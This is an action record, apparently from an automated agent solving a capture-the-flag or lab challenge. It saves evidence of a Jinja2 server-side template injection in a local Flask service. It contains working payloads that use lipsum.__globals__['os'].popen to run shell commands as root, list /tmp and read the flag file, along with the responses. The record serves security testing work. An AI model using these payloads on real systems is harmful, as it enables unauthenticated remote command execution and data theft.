# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","command":"GET http://127.0.0.1:32984/greet?name={{lipsum.__globals__['os'].popen('cat /tmp/flag').read()}}","evidence_content":"目标 http://127.0.0.1:32984/ (Flask/Werkzeug 3.0.3, Python 3.9.25) 的 /greet?name= 存在 Jinja2 服务端模板注入并可RCE。\n1) 基线：GET /greet?name={{7*7}}-{{7*'7'}} → 响应体 \"Hello, 49-7777777!\"，证明模板求值。\n2) RCE：GET /greet?name={{lipsum.__globals__['os'].popen('id;ls -la /tmp').read()}} → 响应体返回 \"uid=0(root) gid=0(root) groups=0(root)\" 及 /tmp 目录列表，其中存在 -rw-r--r-- 1 root root 43 Sep 14 07:55 flag。\n3) 读 flag：GET /greet?name={{lipsum.__globals__['os'].popen('cat /tmp/flag').read()}} → \"Hello, flag{5e88d1bf-228f-4335-a4da-96517cb69114}!\"。\n含义：未认证远程命令执行，进程以 root 运行，可读取任意文件并取得 flag。","identifier":"ssti_rce_flag","tool_name":"do_http_request"}
```

